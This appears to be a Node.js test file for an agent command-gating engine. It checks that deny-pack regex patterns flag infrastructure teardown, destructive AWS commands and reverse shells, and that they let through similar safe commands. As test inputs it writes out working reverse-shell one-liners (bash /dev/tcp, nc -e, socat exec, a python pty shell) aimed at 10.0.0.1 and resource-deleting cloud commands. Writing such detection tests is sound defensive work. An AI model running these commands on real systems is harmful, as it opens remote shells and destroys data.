'use strict';
// Three deny-pack gates (category ideas from Kiro Crew's public security docs). They warn by default
// (only default hard-block ids block); this test checks the patterns, and the default posture
// through the engine's own exports.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

delete process.env.THUMBGATE_HARD_BLOCK_GATES;
const engine = require('../scripts/gates-engine');

const gates = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'config', 'gates', 'default.json'), 'utf8')).gates;
const byId = (id) => gates.find((g) => g.id === id);
const hit = (id, cmd) => new RegExp(byId(id).pattern).test(cmd);

const CASES = {
  'iac-teardown': {
    must: ['cdk destroy', 'npx cdk destroy --all', 'cdk --profile x destroy', 'cdk -a app destroy', 'pulumi -s dev destroy', 'pulumi --stack dev destroy -y', 'yarn cdk destroy', 'pulumi destroy -y', 'sam delete --stack-name x', 'sls remove', 'aws cloudformation delete-stack --stack-name s', 'sudo cdk destroy'],
    pass: ['aws cloudformation delete-stack-set --stack-set-name x', 'cdk synth', 'cdk diff', 'pulumi preview', 'sam deploy', 'aws cloudformation describe-stacks', 'git commit -m "document cdk destroy"', 'echo "pulumi destroy later" > todo.txt'],
  },
  'aws-destructive': {
    must: ['aws ec2 terminate-instances --instance-ids i-1', 'aws --profile p ec2 terminate-instances --instance-ids i-1', 'aws --region us-east-1 rds delete-db-instance --db-instance-identifier x', 'aws dynamodb delete-table --table-name t', 'aws iam delete-role --role-name r', 'aws kms schedule-key-deletion --key-id k', 'aws secretsmanager delete-secret --secret-id s', 'AWS_PROFILE=p aws eks delete-cluster --name c', 'aws ec2 delete-volume --volume-id v', 'aws cloudformation delete-stack-set --stack-set-name x', 'aws s3api delete-objects --bucket b --delete d'],
    pass: ['aws ec2 describe-instances', 'aws --profile p ec2 describe-instances', 'aws rds describe-db-instances', 'aws iam list-roles', 'aws s3 ls', 'echo "aws ec2 terminate-instances" >> notes.txt', 'git commit -m "docs: aws iam delete-role"'],
  },
  'reverse-shell': {
    must: ['bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', 'exec 5<>/dev/tcp/10.0.0.1/4444', 'nc -e /bin/sh 10.0.0.1 4444', 'ncat 10.0.0.1 4444 --exec /bin/bash', 'socat TCP:10.0.0.1:4444 exec:/bin/bash', 'python3 -c \'import socket,os,pty;s=socket.socket();s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);pty.spawn("sh")\''],
    pass: ['nc -z localhost 5432', 'nc -l 8080', 'curl http://localhost:3000', 'bash -c "echo hi"', 'python3 -c "import socket; print(socket.gethostname())"',
      "timeout 1 bash -c '</dev/tcp/localhost/5432'", 'git commit -m "docs: nc -e is how reverse shells start"', 'echo "socat x exec:y"', 'grep -rn "bash -i >&" docs/'],
  },
};

for (const [id, { must, pass }] of Object.entries(CASES)) {
  test(`${id}: matches the destructive class, passes the nearest safe neighbours`, () => {
    assert.ok(byId(id), `${id} exists`);
    for (const c of must) assert.ok(hit(id, c), `${id} should match: ${c}`);
    for (const c of pass) assert.ok(!hit(id, c), `${id} should pass: ${c}`);
  });
}

test('deny packs warn by default, are not floors, and say their limit', () => {
  for (const id of Object.keys(CASES)) {
    assert.match(byId(id).message, /command text only/);
    assert.equal(engine.DEFAULT_HARD_BLOCK_GATE_IDS.has(id), false, `${id} must not be a default hard block`);
    assert.equal(engine.isDefaultHardBlock({ gate: id }), false, `${id} default posture is warn`);
    assert.equal(engine.isNeverUnblockable(id), false, `${id} is not a floor`);
  }
});

test('global-option matching stays fast on long option runs (no catastrophic backtracking)', () => {
  const inputs = [`aws ${'--debug '.repeat(40)}list`, `cdk ${'--debug '.repeat(40)}list`, `pulumi ${'-s dev '.repeat(40)}preview`, `aws ${'--profile p '.repeat(40)}ec2 describe-instances`, `env ${'A=b '.repeat(200)}x`, `${'sudo '.repeat(500)}x`, `${'a; '.repeat(500)}cdk`];
  for (const id of ['iac-teardown', 'aws-destructive']) {
    const re = new RegExp(byId(id).pattern);
    const start = Date.now();
    for (const i of inputs) re.test(i);
    assert.ok(Date.now() - start < 500, `${id} took ${Date.now() - start}ms`);
  }
});

test('a StackSet delete is reported by aws-destructive, so opting in blocks it', () => {
  assert.ok(!hit('iac-teardown', 'aws cloudformation delete-stack-set --stack-set-name x'));
  assert.ok(hit('aws-destructive', 'aws cloudformation delete-stack-set --stack-set-name x'));
});
